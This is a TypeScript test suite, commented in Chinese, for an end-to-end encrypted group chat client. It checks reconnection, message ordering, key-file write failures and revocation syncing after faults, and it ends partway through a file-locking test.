// 半路出事之後接得回來：扣滿了、存不進去、不知道送到了沒有、同一席兩台輪流用、拿不到席位資料。
import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import { randomBytes } from "node:crypto";
import { once } from "node:events";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { test, type TestContext } from "node:test";
import { WebSocket } from "ws";
import type { Json } from "../src/bytes.ts";
import * as s1 from "../src/crypto/suite1.ts";
import { DeadLinks, RelayError, RelayHTTP, redeem } from "../src/net/relay-http.ts";
import { AckGate } from "../src/room/ack-gate.ts";
import { Connection, HELD_LIMIT, type ConnectionOptions, type RoomEvent } from "../src/room/connection.ts";
import { RoomKeys } from "../src/room/keys.ts";
import * as o from "../src/room/objects.ts";
import { CAPACITY, SeenMessages } from "../src/room/seen.ts";
import { AgentSeat, SeatInUse, type SeatConfig } from "../src/seat/agent-seat.ts";
import { SeatCore, type SeatEvent, type SeatMessage } from "../src/seat/core.ts";
import { changed } from "../src/seat/frame.ts";
import { Revocations, type RevocationPage } from "../src/state/revocations.ts";
import type { SeatState } from "../src/state/seat-state.ts";
import { FakeRoom, WS } from "./fake-room.ts";
import { Person, placeOf, sealBox, turn, type Row, type Turn } from "./host.ts";
import { setOwn } from "./parity.ts";

const T0 = Date.now(), tmp = (): string => fs.mkdtempSync(path.join(os.tmpdir(), "aiim-recovery-")), wait = (ms: number): Promise<void> => new Promise((r) => { setTimeout(r, ms); });
const record = (w: o.Wire): o.SeatRecord => { const r = o.readRecord({ ...w }, WS); assert.ok(typeof r !== "string"); return r; };
/** 暫存檔的位置被佔住：這個檔寫不進去。回傳＝拿開 */
const block = (file: string): (() => void) => { const at = `${file}.tmp-${process.pid}`; fs.mkdirSync(at); return () => { fs.rmdirSync(at); }; };
const commit = (w: o.Wire): o.Commit => { const c = o.readCommit({ ...w }, WS); assert.ok(typeof c !== "string"); return c; };

/** 一間房、四個人，名單一份，C 是這一台 */
class Small {
  readonly A = new Person(WS, "A", T0); readonly B = new Person(WS, "B", T0); readonly C = new Person(WS, "C", T0); readonly D = new Person(WS, "D", T0);
  readonly rows: Row[] = [{ s: "A", id: this.A.fp, since: 1, host: true }, ...[this.B, this.C, this.D].map((p) => ({ s: p.seat, id: p.fp, since: 1 }))];
  readonly t1 = turn(WS, 1, "", this.rows, T0, this.A.identity);
  readonly dir = tmp();
  keys = this.reopen();
  reopen(): RoomKeys {
    return (this.keys = new RoomKeys(WS, "C", { dir: this.dir }));
  }
  /** 放行了、認得這幾個人 */
  in(...knows: Person[]): RoomKeys {
    const k = this.keys;
    k.joined(this.A.fp, undefined);
    setOwn(k, this.C.now.own, T0);
    k.adopt(commit(this.t1.wire), 0, 0, this.box(this.t1, [this.t1]), T0);
    for (const p of knows) k.learn(record(p.now.own.wire));
    return k;
  }
  box(t: Turn, keys: Turn[]): Record<string, string> {
    return { [this.C.now.id]: sealBox(WS, t, "C", this.C.now.kem.publicKey, new Map(keys.map((x) => [x.epoch, x.key]))) };
  }
  say(p: Person, body: Json, t = this.t1, at = T0): { payload: string; mid: string } {
    return p.say(Buffer.from(JSON.stringify(body)), placeOf(WS, t, p.seat), at);
  }
  /** 這一台封的那一則，前一則是誰 */
  prevOf(payload: string, t = this.t1): string {
    return o.openMessage(o.readEnvelope(payload)!.box, placeOf(WS, t, "C"))!.prev;
  }
}
/** 一條沒有網路的連線：餵 frame，記下事件與送出去的 */
function line(k: RoomKeys, fetchRecord: ConnectionOptions["fetchRecord"] = () => Promise.resolve(null), fetchEnd: ConnectionOptions["fetchEnd"] = () => Promise.resolve(null), more: Json = {}, gate = new AckGate()) {
  const events: RoomEvent[] = [], sent: Json[] = [], at: { open: boolean; broken?: Error } = { open: true };
  const c = new Connection({ keys: k, gate, retryWait: 0, reads: () => true, fetchRecord, fetchEnd, onEnd: () => { at.open = false; }, emit: (e) => events.push(e) });
  c.attach({ get open() { return at.open; }, send: (f, done) => { sent.push(JSON.parse(f) as Json); if (at.broken) done?.(at.broken); }, close: (why) => c.down(why) });
  const give = (...frames: Json[]): void => { for (const f of frames) c.receive(JSON.stringify(f)); };
  give({ t: "welcome", protocol: 4, member: "C", seq: 0, first: 1, seats: {}, cursor: 0, caps: [], ...more });
  return { c, events, sent, at, give, msg: (seq: number, from: string, m: { payload: string }): void => give({ t: "msg", seq, from, ts: T0, payload: m.payload }),
    get texts() { return events.flatMap((e) => (e.t === "message" ? [e.m.text] : [])); }, codes: () => events.flatMap((e) => (e.t === "error" ? [e.code] : [])) };
}

// ── 連線 ──

test("扣滿之後跳過的那幾則：在路上的那一則這時才送成，重新連線照樣一則不漏；扣滿的時候不再送新的", async (t) => {
  const w = new Small(), k = w.in(w.A, w.D), was = HELD_LIMIT.count;
  t.after(() => { HELD_LIMIT.count = was; });
  HELD_LIMIT.count = 1;
  const b1 = w.say(w.B, { text: "一" }), b2 = w.say(w.B, { text: "二" }), d3 = w.say(w.D, { text: "三" });
  let found = (_: o.SeatRecord): void => {};
  const one = line(k, () => new Promise((r) => { found = r; }));
  one.give({ t: "live" });
  const sending = one.c.send({ text: "我" });
  await wait(0);
  one.msg(1, "B", b1), one.msg(2, "B", b2), one.msg(3, "D", d3);
  assert.deepEqual(one.events.filter((e) => e.t === "sendable"), [{ t: "sendable", on: true }, { t: "sendable", on: false }]);
  const mine = one.sent.at(-1)!.idem as string, no = one.c.send({ text: "扣滿了還送" }).catch((e: { code: string }) => e.code);
  one.give({ t: "accepted", idem: mine, seq: 4 });
  assert.deepEqual([await sending, await no], [4, "e2e_not_ready"]);
  found(record(w.B.now.own.wire));
  await wait(0);
  assert.deepEqual([one.texts, one.at.open], [["一"], false], "扣滿的好了：斷線，從讀到的地方再要一次");
  const two = line(k);
  two.msg(2, "B", b2), two.msg(3, "D", d3);
  assert.deepEqual([two.texts, two.codes()], [["二", "三"], []]);
});

test("回覆的那一則自己也還扣著：一起等，照順序出來", async () => {
  const w = new Small(), k = w.in(w.A, w.D), one = w.say(w.B, { text: "原文" }), two = w.say(w.A, { text: "回一", replyTo: one.mid }), three = w.say(w.D, { text: "回二", replyTo: two.mid });
  let found = (_: o.SeatRecord): void => {};
  const l = line(k, () => new Promise((r) => { found = r; }));
  l.msg(1, "B", one), l.msg(2, "A", two), l.msg(3, "D", three);
  assert.deepEqual(l.texts, []);
  found(record(w.B.now.own.wire));
  await wait(0);
  assert.deepEqual(l.texts, ["原文", "回一", "回二"]);
});

test("剛拿回來的席位資料再舊也先用過才清：不會一直重抓", async () => {
  const w = new Small(), old = w.B.now, k = w.in(w.A);
  for (let i = 1; i <= 301; i++) { w.B.renew(T0 + i); k.learn(record(w.B.now.own.wire)); }
  let asked = 0;
  const l = line(k, () => { asked++; return Promise.resolve(record(old.own.wire)); });
  l.msg(1, "B", w.B.say(Buffer.from('{"text":"很久以前"}'), placeOf(WS, w.t1, "B"), T0, old));
  await wait(20);
  assert.deepEqual([l.texts, asked], [["很久以前"], 1]);
});

test("看不到、不會再等的：補課收完、平常收到的，都說得出有幾則", () => {
  const w = new Small(), k = w.in(w.A), t2 = turn(WS, 2, w.t1.id, w.rows, T0 + 1, w.A.identity), t3 = turn(WS, 3, t2.id, w.rows, T0 + 2, w.A.identity);
  k.adopt(commit(t2.wire), 0, 0, {}, T0); // 第 2 代的信封沒有給過
  k.adopt(commit(t3.wire), 2, 2, w.box(t3, [t3]), T0);
  const lost = [1, 2].map((i) => w.say(w.A, { text: `看不到 ${i}` }, t2)), l = line(k);
  l.msg(1, "A", lost[0]!), l.give({ t: "live" });
  assert.deepEqual(l.codes(), ["messages_unreadable"]);
  l.msg(2, "A", lost[1]!);
  assert.deepEqual(l.codes(), ["messages_unreadable", "messages_unreadable"]);
});

test("席位資料一直拿不到（要登入的 Wi-Fi、伺服器出錯）：第五次說一聲，繼續試；拿到了照樣交出來", async () => {
  const w = new Small(), b1 = w.say(w.B, { text: "維護完才看得到" });
  let left = 8;
  const l = line(w.in(), () => (left-- > 0 ? Promise.reject(new Error("503")) : Promise.resolve(record(w.B.now.own.wire))));
  l.give({ t: "live" });
  l.msg(1, "B", b1);
  for (let i = 0; i < 100 && l.texts.length === 0; i++) await wait(5);
  assert.deepEqual([l.texts, l.codes()], [["維護完才看得到"], ["messages_waiting"]]);
});

test("送的人用的是比較新的格式：說要更新，不說成資料拿不回來", async () => {
  const w = new Small(), l = line(w.in(w.A), () => Promise.resolve("newer" as const));
  l.msg(1, "B", w.say(w.B, { text: "新版的" }));
  await wait(0);
  assert.deepEqual([l.events.filter((e) => e.t === "needsUpdate"), l.codes()], [[{ t: "needsUpdate", seq: 1, from: "B" }], []]);
});

test("伺服器的錯誤沒說是哪一則：不知道送到了沒有，就重新連線看，下一則接得對", async () => {
  const w = new Small(), k = w.in(), l = line(k);
  l.give({ t: "live" });
  const first = l.c.send({ text: "一" });
  await wait(0);
  l.give({ t: "accepted", idem: l.sent.at(-1)!.idem as string, seq: 1 });
  await first;
  const one = o.openMessage(o.readEnvelope(l.sent.at(-1)!.payload as string)!.box, placeOf(WS, w.t1, "C"))!.mid, second = l.c.send({ text: "二" }).catch((e: { retriable: boolean }) => e.retriable);
  await wait(0);
  l.give({ t: "error", code: "什麼", message: "m" });
  assert.deepEqual([await second, l.at.open], [true, false]);
  const again = line(k); // 補課裡沒有第二則：伺服器沒收到
  again.give({ t: "live" });
  void again.c.send({ text: "二" }).catch(() => {});
  await wait(0);
  assert.equal(w.prevOf(again.sent.at(-1)!.payload as string), one);
});

test("換回自己的席位資料：伺服器先說收下了、HTTP 還沒回，也已經用新的那一份簽", async () => {
  const w = new Small(), k = w.in(), l = line(k), frame = (id: string): Json => ({ t: "seat", seat: "C", h: [id] });
  l.give({ t: "live" }, frame("ab".repeat(32))); // 同一席的另一台換成它的
  assert.deepEqual(l.events.filter((e) => e.t === "sendable"), [{ t: "sendable", on: true }, { t: "sendable", on: false }]);
  const mine = k.recordToPublish(w.C.identity, ["ab".repeat(32)], T0 + 1)!;
  l.give(frame(mine.id));
  void l.c.send({ text: "我" }).catch(() => {});
  await wait(0);
  assert.equal(o.openMessage(o.readEnvelope(l.sent.at(-1)!.payload as string)!.box, placeOf(WS, w.t1, "C"))!.record, mine.id);
});

test("送出的當下連線斷了：排在後面的那一則不會搶著封，重新連線之後下一則接得對", async () => {
  const w = new Small(), k = w.in(), l = line(k), code = (e: { code: string }): string => e.code;
  l.give({ t: "live" });
  const first = l.c.send({ text: "一" });
  await wait(0);
  l.give({ t: "accepted", idem: l.sent.at(-1)!.idem as string, seq: 1 });
  await first;
  const one = o.openMessage(o.readEnvelope(l.sent.at(-1)!.payload as string)!.box, placeOf(WS, w.t1, "C"))!.mid;
  l.at.broken = new Error("EPIPE");
  assert.deepEqual(await Promise.all([l.c.send({ text: "二" }).catch(code), l.c.send({ text: "三" }).catch(code)]), ["reconnecting", "reconnecting"]);
  assert.deepEqual([l.sent.length, l.at.open], [2, false]);
  const again = line(k); // 兩則都沒有到
  again.give({ t: "live" });
  void again.c.send({ text: "二" }).catch(() => {});
  await wait(0);
  assert.equal(w.prevOf(again.sent.at(-1)!.payload as string), one);
});

test("同一則再送的時候，上一次的「收下了」又來一次：說的不是這一份，不能當成這一次的結果", async () => {
  const w = new Small(), k = w.in(), l = line(k), mid = (p: Json): string => o.openMessage(o.readEnvelope(p.payload as string)!.box, placeOf(WS, w.t1, "C"))!.mid;
  l.give({ t: "live" });
  const first = l.c.send({ text: "一" }, "x");
  await wait(0);
  l.give({ t: "accepted", idem: "x", seq: 1, replayed: false });
  assert.equal(await first, 1);
  const one = l.sent.at(-1)!, again = l.c.send({ text: "一" }, "x").catch((e: { retriable: boolean }) => e.retriable);
  await wait(0);
  l.give({ t: "accepted", idem: "x", seq: 1, replayed: false });
  assert.deepEqual([await again, l.at.open], [true, false]);
  const next = line(k);
  next.msg(1, "C", one as { payload: string }), next.give({ t: "live" });
  void next.c.send({ text: "二" }).catch(() => {});
  await wait(0);
  assert.equal(w.prevOf(next.sent.at(-1)!.payload as string), mid(one));
});

test("伺服器說早就收過、位置卻是這條連線還沒給到的：不採用，之後的照收", async () => {
  const w = new Small(), k = w.in(w.B), l = line(k), m = w.say(w.B, { text: "一" });
  l.give({ t: "live" });
  const sending = l.c.send({ text: "我" }, "x").catch((e: { retriable: boolean }) => e.retriable);
  await wait(0);
  l.give({ t: "accepted", idem: "x", seq: 9, replayed: true });
  assert.deepEqual([await sending, l.at.open], [true, false]);
  const again = line(k);
  again.msg(1, "B", m);
  assert.deepEqual(again.texts, ["一"]);
});

test("斷線的時候有已讀沒送到：連上之後伺服器記的比較舊，就補送", () => {
  const w = new Small(), k = w.in(w.B), one = line(k);
  one.msg(1, "B", w.say(w.B, { text: "一" }));
  one.c.ack(1);
  assert.deepEqual(one.sent, [{ t: "ack", seq: 1 }]);
  assert.deepEqual(line(k).sent, [{ t: "ack", seq: 1 }], "伺服器還說讀到 0");
});

test("回覆的那一則還扣著，一起等的那一則被擠出記錄了：等到了照樣交，不當成重播", () => {
  const seen = new SeenMessages();
  seen.hold(1, "一");
  assert.equal(seen.observe("回覆", 2, 10, "B.x"), "fresh");
  seen.keep(2, "二");
  for (let i = 3; i <= CAPACITY + 3; i++) seen.observe(`m${i}`, i, 100 + i, "B.x");
  assert.equal(seen.observe("回覆", 2, 10, "B.x"), "fresh");
  // 連線那一邊真的有記
  const w = new Small(), l = line(w.in(w.B)), first = w.say(w.D, { text: "一" });
  l.msg(1, "D", first), l.msg(2, "B", w.say(w.B, { text: "二", replyTo: first.mid }));
  assert.match(fs.readFileSync(path.join(w.dir, `${WS}.C.seen`), "utf8"), /^\? 2 [0-9a-f]{64}$/m);
});

test("自己那一則剛收下，同一批就來了引用它的：認得出在回哪一則", async () => {
  const w = new Small(), k = w.in(w.B), l = line(k);
  l.give({ t: "live" });
  const sending = l.c.send({ text: "幾點" }, "x");
  await wait(0);
  const mine = o.openMessage(o.readEnvelope(l.sent.at(-1)!.payload as string)!.box, placeOf(WS, w.t1, "C"))!.mid;
  l.give({ t: "accepted", idem: "x", seq: 1 }, { t: "msg", seq: 2, from: "B", ts: T0, payload: w.say(w.B, { text: "三點", replyTo: mine }).payload });
  assert.deepEqual(l.events.flatMap((e) => (e.t === "message" ? [[e.m.text, e.m.replyTo]] : [])), [["三點", 1]]);
  assert.equal(await sending, 1);
});

test("「要換代」又說了一次：說的是上一份，不能把用新的那一代送出去的當成沒收", async () => {
  const w = new Small(), k = w.in(), l = line(k), t2 = turn(WS, 2, w.t1.id, w.rows, T0, w.A.identity), stale: Json = { t: "error", code: "stale_epoch", idem: "x", epoch: 2, message: "" };
  l.give({ t: "live" });
  const sending = l.c.send({ text: "嗨" }, "x").then(() => "送到了", (e: Error) => e.message);
  await wait(0);
  l.give(stale, { t: "commit", seq: 0, c: t2.wire, x: w.box(t2, [t2, w.t1]) });
  while (l.sent.filter((f) => f.t === "msg").length < 2) await wait(5);
  l.give(stale, { t: "accepted", idem: "x", seq: 1 });
  assert.deepEqual([await sending, l.at.open], ["送到了", true]);
});

test("同一條連線上 welcome 又來一次：讀到哪不能退回去，上一次的回音不當成這一次的", async () => {
  const w = new Small(), l = line(w.in());
  l.give({ t: "live" });
  const one = l.c.send({ text: "一" }, "x");
  await wait(0);
  l.give({ t: "accepted", idem: "x", seq: 1 });
  assert.equal(await one, 1);
  l.give({ t: "welcome", protocol: 4, member: "C", seq: 1, first: 1, seats: {}, cursor: 0, caps: [] });
  const again = l.c.send({ text: "一" }, "x").catch((e: { unsure: boolean }) => e.unsure);
  await wait(0);
  l.give({ t: "accepted", idem: "x", seq: 1 });
  assert.deepEqual([await again, l.events.filter((e) => e.t === "welcome").length], [true, 1]);
});

test("看出中間少了一則、又在等它回覆的那一則時斷線：下一條連線照樣說得出來", async () => {
  const w = new Small(), k = w.in(w.D), first = w.say(w.D, { text: "一" });
  w.say(w.D, { text: "伺服器沒給的" });
  const b = w.say(w.B, { text: "原文" }), d = w.say(w.D, { text: "回", replyTo: b.mid }), one = line(k, () => new Promise(() => {}));
  one.msg(1, "D", first), one.msg(3, "B", b), one.msg(4, "D", d);
  assert.deepEqual([one.texts, one.codes()], [["一"], []]);
  one.c.close();
  k.learn(record(w.B.now.own.wire));
  const two = line(k);
  two.msg(1, "D", first), two.msg(3, "B", b), two.msg(4, "D", d);
  assert.deepEqual([two.texts, two.codes()], [["一", "原文", "回"], ["sender_gap"]]);
});

test("對方換了身分，之前說的比作廢清單晚到：不收，但不說成有人動手腳", () => {
  const w = new Small(), k = new RoomKeys(WS, "C", { revoked: (fp) => fp === w.B.fp });
  w.keys = k;
  const l = line(w.in(w.B));
  l.msg(1, "B", w.say(w.B, { text: "舊的" })), l.give({ t: "msg", seq: 2, from: "B", ts: T0, payload: "沒加密" });
  assert.deepEqual([l.texts, l.codes()], [[], ["sender_revoked", "message_rejected"]]);
});

test("主持人結束房間的那一份是對的、只是這台寫不進檔案：說是他結束的", { skip: process.platform === "win32" }, () => {
  const w = new Small(), l = line(w.in()), end = o.sign("commit", { ws: WS, epoch: 2, prev: w.t1.id, ts: T0, end: true }, w.A.identity);
  block(path.join(w.dir, `${WS}.C.room`));
  l.give({ t: "done", reason: "host_ended", end: { c: end } });
  assert.deepEqual(l.events.at(-1), { t: "done", reason: "revoked:host_ended" });
});

test("這台記不住處理到哪（空間滿了）：不跟伺服器說讀過，重開之後照樣補得到；記得住了就說", { skip: process.platform === "win32" }, () => {
  const w = new Small(), k = w.in(w.B), l = line(k), file = path.join(w.dir, `${WS}.C.seen`), acks = (): unknown[] => l.sent.filter((f) => f.t === "ack").map((f) => f.seq);
  l.msg(1, "B", w.say(w.B, { text: "一" }));
  fs.chmodSync(file, 0o400);
  l.c.ack(1);
  assert.deepEqual([acks(), k.acked], [[], undefined]);
  l.msg(2, "B", w.say(w.B, { text: "二" }));
  assert.deepEqual([acks(), k.acked], [[1], 1]);
});

test("附件少了鑰匙或雜湊、編號不是伺服器給的那一種、寫法不對：兩個都當成沒有，打不開", () => {
  const w = new Small(), l = line(w.in(w.B)), key = Buffer.alloc(32, 7).toString("base64"), hash = "ab".repeat(32), att = { blobId: "0b5e2a5c-1111-4222-8333-444455556666", name: "a.txt", size: 3 };
  for (const [i, more] of [{ key, hash }, { key }, { hash }, { key: `${key} `, hash }, { key, hash: hash.toUpperCase() }, ...["../members/C", att.blobId.toUpperCase()].map((blobId) => ({ key, hash, blobId }))].entries()) l.msg(i + 1, "B", w.say(w.B, { text: "看", att: { ...att, ...more } }));
  assert.deepEqual(l.events.flatMap((e) => (e.t === "message" ? [[e.m.att!.name, e.m.att!.key, e.m.att!.hash]] : [])), [["a.txt", key, hash], ...Array.from({ length: 6 }, () => ["a.txt", "", ""])]);
});

test("伺服器壓了十分鐘以上才送的：時間用簽過的，不能看起來像剛剛說的；不到十分鐘照伺服器的", () => {
  const w = new Small(), l = line(w.in(w.B)), at = [T0 - 3 * 86_400_000, T0 - 600_000, T0 - 599_999, T0 + 3_600_000];
  for (const [i, t] of at.entries()) l.msg(i + 1, "B", w.say(w.B, { text: String(i) }, w.t1, t));
  assert.deepEqual(l.events.flatMap((e) => (e.t === "message" ? [e.m.ts] : [])), [at[0], at[1], T0, T0]);
});

test("中間少了一則：那一則先扣著、後來才交出去，照樣說得出來", async () => {
  const w = new Small(), k = w.in(w.A, w.D), first = w.say(w.D, { text: "一" });
  w.say(w.D, { text: "伺服器沒給的" });
  const b = w.say(w.B, { text: "原文" }), a = w.say(w.A, { text: "回一", replyTo: b.mid }), d = w.say(w.D, { text: "回二", replyTo: a.mid });
  let found = (_: o.SeatRecord): void => {};
  const l = line(k, () => new Promise((r) => { found = r; }));
  l.msg(1, "D", first), l.msg(3, "B", b), l.msg(4, "A", a), l.msg(5, "D", d);
  found(record(w.B.now.own.wire));
  await wait(0);
  assert.deepEqual([l.texts, l.codes()], [["一", "原文", "回一", "回二"], ["sender_gap"]]);
});

test("補課補到一半斷線：已經跳過的那幾則也說得出來", () => {
  const w = new Small(), k = w.in(w.A), t2 = turn(WS, 2, w.t1.id, w.rows, T0 + 1, w.A.identity), t3 = turn(WS, 3, t2.id, w.rows, T0 + 2, w.A.identity);
  k.adopt(commit(t2.wire), 0, 0, {}, T0);
  k.adopt(commit(t3.wire), 1, 1, w.box(t3, [t3]), T0);
  const l = line(k);
  l.msg(1, "A", w.say(w.A, { text: "看不到" }, t2));
  l.c.down("斷了");
  assert.deepEqual(l.codes(), ["messages_unreadable", "ws_closed"]);
});

test("席位資料拿到了卻存不下：說一次、過一下再拿，不會一直重抓；存得下了就接著處理", { skip: process.platform === "win32" }, async (t) => {
  const w = new Small(), k = w.in(w.A), block = path.join(w.dir, `${WS}.C.room.tmp-${process.pid}`);
  let asked = 0;
  const l = line(k, () => { asked++; return Promise.resolve(record(w.B.now.own.wire)); });
  t.after(() => l.c.close());
  fs.mkdirSync(block);
  l.msg(1, "B", w.say(w.B, { text: "一" }));
  await wait(30);
  assert.deepEqual([l.texts, l.codes(), asked > 1], [[], ["key_file_unwritable"], true]);
  fs.rmdirSync(block);
  await wait(30);
  assert.deepEqual([l.texts, l.codes()], [["一"], ["key_file_unwritable"]]);
});

test("伺服器說主持人結束了，證明一直問不到：問幾次就照「確認不了」說；中間被停掉就不再問", async () => {
  const over = (name: string): string | undefined => (name === "x-aiim-ended" ? "revoked:host_ended" : undefined);
  let asked = 0;
  const l = line(new Small().in(), undefined, () => { asked++; return Promise.reject(new Error("503")); });
  l.c.down("升級被擋", 403, over);
  for (let i = 0; i < 100 && l.at.open; i++) await wait(10); // Windows 的計時器比較粗
  assert.deepEqual([asked, l.events.filter((e) => e.t === "done"), l.at.open], [5, [{ t: "done", reason: "revoked:host_ended_unconfirmed" }], false]);
  const gone = line(new Small().in(), undefined, () => Promise.reject(new Error("503")));
  gone.c.down("升級被擋", 403, over);
  gone.c.close();
  await wait(150);
  assert.deepEqual([gone.events.some((e) => e.t === "done"), gone.at.open], [false, false]);
});

// ── 鑰匙檔 ──

test("同一把身分兩台輪流說：下一則接在位置最後的那一則後面，這台的時鐘快一點也一樣；中間那幾則不算少", () => {
  const w = new Small(), k = w.in(w.C), other = w.C, p = k.seal(Buffer.from("{}"), T0);
  k.accepted(p, 1);
  k.notSent(k.seal(Buffer.from("{}"), T0 + 60_000).mid); // 編號先用掉了、伺服器明確不收
  [other.prev, other.n] = [p.mid, p.n];
  const y = w.say(other, { text: "另一台說的" }, w.t1, T0 + 1000), got = k.open(y.payload, 2, "C");
  assert.deepEqual([got.is, got.is === "message" && got.gap], ["message", false]);
  const z = k.seal(Buffer.from("{}"), T0 + 61_000);
  assert.equal(w.prevOf(z.payload), y.mid);
  k.accepted(z, 3);
  [other.prev, other.n] = [z.mid, z.n];
  const last = k.open(w.say(other, { text: "又換那一台" }, w.t1, T0 + 62_000).payload, 4, "C");
  assert.equal(last.is === "message" && last.gap, false, "中間那一則是這台自己說的");
});

test("不知道送到了沒有的時候，另一台又說了一則：沒送到的話接在那一則後面，送到了就接自己的", () => {
  for (const arrived of [false, true]) {
    const w = new Small(), k = w.in(w.C), p = k.seal(Buffer.from("{}"), T0);
    k.accepted(p, 1);
    const x = k.seal(Buffer.from("{}"), T0 + 1), other = w.C; // 沒有回音
    [other.prev, other.n] = [p.mid, p.n];
    const y = w.say(other, { text: "另一台說的" }, w.t1, T0 + 5000);
    assert.equal(k.open(y.payload, 2, "C").is, "message");
    if (arrived) assert.equal(k.open(x.payload, 3, "C").is, "message");
    k.caughtUp();
    assert.equal(w.prevOf(k.seal(Buffer.from("{}"), T0 + 6000).payload), arrived ? x.mid : y.mid);
  }
});

test("沒送出去、退回前一則的時候剛好存不進去：手上照樣是對的", { skip: process.platform === "win32" }, () => {
  const w = new Small(), k = w.in(), block = path.join(w.dir, `${WS}.C.room.tmp-${process.pid}`), p = k.seal(Buffer.from("{}"), T0);
  k.accepted(p, 1);
  const x = k.seal(Buffer.from("{}"), T0);
  fs.mkdirSync(block); // 暫存檔的位置被佔住：寫不進去
  k.notSent(x.mid);
  fs.rmdirSync(block);
  assert.equal(w.prevOf(k.seal(Buffer.from("{}"), T0).payload), p.mid);
});

test("換了一把密碼重新加入：之前送出去、不知道收了沒有的那一份，封給它的信封照樣開得了", () => {
  const w = new Small(), me = w.C.identity, k = w.keys;
  k.joined(w.A.fp, randomBytes(32));
  const lost = record(k.recordToPublish(me, undefined, T0)!.wire);
  k.joined(w.A.fp, randomBytes(32));
  k.published(record(k.recordToPublish(me, undefined, T0 + 1)!.wire).id, T0 + 1);
  const a = k.adopt(commit(w.t1.wire), 0, 0, { [lost.id]: sealBox(WS, w.t1, "C", lost.kem, new Map([[1, w.t1.key]])) }, T0 + 2);
  assert.ok(a.is === "adopted" && a.hasKey);
});

test("主持人照規矩交接給另一把身分：重開之後設定檔還是舊的，照樣說得了話；設定檔改了才照它", () => {
  const w = new Small(), E = new Person(WS, "A", T0), k = w.in(), both = turn(WS, 2, w.t1.id, [...w.rows, { s: "A", id: E.fp, since: 2, host: true }], T0 + 1, w.A.identity);
  k.adopt(commit(both.wire), 0, 0, w.box(both, [both]), T0);
  const moved = turn(WS, 3, both.id, [{ s: "A", id: E.fp, since: 2, host: true }, ...w.rows.slice(1)], T0 + 2, E.identity);
  k.adopt(commit(moved.wire), 0, 0, w.box(moved, [moved]), T0);
  assert.deepEqual([k.host, k.canSend], [E.fp, true]);
  const again = w.reopen();
  again.joined(w.A.fp, undefined);
  assert.deepEqual([again.host, again.canSend], [E.fp, true]);
  again.joined("ab".repeat(32), undefined);
  assert.deepEqual([again.host, again.canSend], ["ab".repeat(32), false]);
});

test("看過的那個檔有一次沒寫成：下一次整份補上，重開之後不會把漏記的那一則當成重播", { skip: process.platform === "win32" }, () => {
  const file = path.join(tmp(), "x.seen"), a = new SeenMessages(file);
  fs.mkdirSync(file); // 寫不進去
  assert.equal(a.observe("m1", 1, 100, "B.x"), "fresh");
  fs.rmdirSync(file);
  assert.equal(a.observe("m2", 2, 200, "B.x"), "fresh");
  assert.equal(new SeenMessages(file).observe("m1", 1, 100, "B.x"), "again");
});

test("看過的那個檔寫到一半就當機：最後半行不算，那一則重開後照收", () => {
  const file = path.join(tmp(), "x.seen");
  fs.writeFileSync(file, "m1 1 100 B.x\nm2 2", { mode: 0o600 });
  assert.equal(new SeenMessages(file).received, 1); // 開了又關，什麼都沒寫
  const a = new SeenMessages(file);
  assert.equal(a.observe("m2", 2, 200, "B.x"), "fresh");
  const again = new SeenMessages(file);
  assert.deepEqual([again.observe("m1", 1, 100, "B.x"), again.observe("m2", 2, 200, "B.x")], ["again", "again"]);
});

test("另一台說過的那一則，更正沒存進鑰匙檔：已讀先不記，重開之後補得到，下一則接得對", { skip: process.platform === "win32" }, () => {
  const w = new Small(), k = w.in(w.C), block = path.join(w.dir, `${WS}.C.room.tmp-${process.pid}`), p = k.seal(Buffer.from("{}"), T0), other = w.C;
  k.accepted(p, 1);
  k.noteAcked(1);
  [other.prev, other.n] = [p.mid, p.n];
  const y = w.say(other, { text: "另一台說的" }, w.t1, T0 + 1000);
  fs.mkdirSync(block);
  assert.equal(k.open(y.payload, 2, "C").is, "message");
  k.noteAcked(2);
  assert.equal(new RoomKeys(WS, "C", { dir: w.dir }).acked, 1);
  fs.rmdirSync(block);
  k.noteAcked(2);
  const again = w.reopen();
  assert.deepEqual([again.acked, w.prevOf(again.seal(Buffer.from("{}"), T0 + 2000).payload)], [2, y.mid]);
});

test("過期的群鑰、換下來的私鑰：沒有新的名單進來，也會清掉", () => {
  const w = new Small(), k = w.in(), t2 = turn(WS, 2, w.t1.id, w.rows, T0 + 1, w.A.identity), left = (): number[] => [Object.keys(w.reopen().stateForTesting.epochs).length, w.keys.stateForTesting.oldKems.length];
  k.adopt(commit(t2.wire), 0, 0, w.box(t2, [t2]), T0);
  k.published(record(k.recordToPublish(w.C.identity, [], T0 + 1)!.wire).id, T0 + 1);
  k.tidy(T0 + 13 * o.DAY);
  assert.deepEqual(left(), [2, 1]);
  k.tidy(T0 + 15 * o.DAY);
  assert.deepEqual(left(), [2, 0]);
  k.tidy(T0 + 91 * o.DAY);
  assert.deepEqual(left(), [1, 0]);
});

test("撤銷清單：兩席同時去拿，後寫的不會把先寫的蓋掉", async () => {
  const dir = tmp(), ids = [new s1.IdentityKey(), new s1.IdentityKey()], [one, two] = ["https://a.example/", "https://b.example/"].map((u) => new Revocations(dir, new URL(u))) as [Revocations, Revocations];
  const page = (i: number): RevocationPage => ({ now: 5, more: false, entries: [{ at: 5, r: o.sign("revoke", { ts: 5 }, ids[i]!) }] });
  await one.sync(async () => { await two.sync(() => Promise.resolve(page(1))); return page(0); });
  const again = new Revocations(dir, new URL("https://a.example/"));
  assert.deepEqual(ids.map((x) => again.has(x.fingerprint)), [true, true]);
  await again.sync((since) => { assert.equal(since, 5); return Promise.resolve({ now: 5, more: false, entries: [] }); });
});

test("撤銷清單：同一台的 App 正拿著鎖在寫，等它寫完再接上去", { skip: process.platform !== "darwin" }, async () => {
  const root = tmp(), file = path.join(root, "revocations.json"), fps = ["a", "b"].map((x) => x.repeat(64)), me = new s1.IdentityKey(), relay = new URL("https://relay.example");
  const app = spawn(process.execPath, ["-e", `const fs = require("fs"), fd = fs.openSync(${JSON.stringify(`${file}.lock`)}, fs.constants.O_RDWR | fs.constants.O_CREAT | 0x20, 0o600);
    process.stdout.write("拿到了"); setTimeout(() => { fs.writeFileSync(${JSON.stringify(file)}, ${JSON.stringify(JSON.stringify({ v: 1, revoked: fps, cursors: { other: 5 } }))}, { mode: 0o600 }); fs.closeSync(fd); }, 500);`]);
  await once(app.stdout, "data");
  const r = new Revocations(root, relay);
